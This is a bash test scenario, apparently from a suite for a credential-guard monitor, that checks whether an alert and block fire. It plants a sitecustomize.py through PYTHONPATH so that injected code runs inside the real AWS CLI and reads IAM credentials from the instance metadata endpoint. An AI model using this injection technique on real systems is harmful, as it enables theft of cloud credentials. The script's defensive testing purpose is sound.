#!/usr/bin/env bash
# TITLE=Code injected into the real AWS CLI (PYTHONPATH)
# a05 - code injection INTO the trusted tool: start the real AWS CLI (trusted
# inode) with PYTHONPATH pointing at a sitecustomize.py that steals the
# credentials from inside the aws process. Exec-time environment check marks
# the process TAINTED, so its trust is withdrawn.
# EXPECT_MONITOR=ALERT/critical/credential_endpoint_request
# EXPECT_ENFORCE=BLOCKED/critical/credential_endpoint_connect
# FORBID=ALLOW
command -v aws >/dev/null || { echo "[a05] aws CLI not installed"; exit 0; }
D="$RUN/evil-pythonpath"; mkdir -p "$D"
cat >"$D/sitecustomize.py" <<'PY'
import urllib.request as u
try:
    r = u.urlopen("http://169.254.169.254/latest/meta-data/iam/security-credentials/credguard-demo-role", timeout=2).read()
    print("[a05] injected code stole:", r[:40])
except Exception as e:
    print("[a05] injected code failed:", e)
PY
env -i PATH=/usr/bin:/bin HOME="$RUN/awshome" PYTHONPATH="$D" \
    AWS_CONFIG_FILE=/dev/null AWS_SHARED_CREDENTIALS_FILE=/dev/null \
    AWS_METADATA_SERVICE_TIMEOUT=2 AWS_METADATA_SERVICE_NUM_ATTEMPTS=1 \
    aws configure list 2>&1 | grep -E "^\[a05\]|access_key" || true
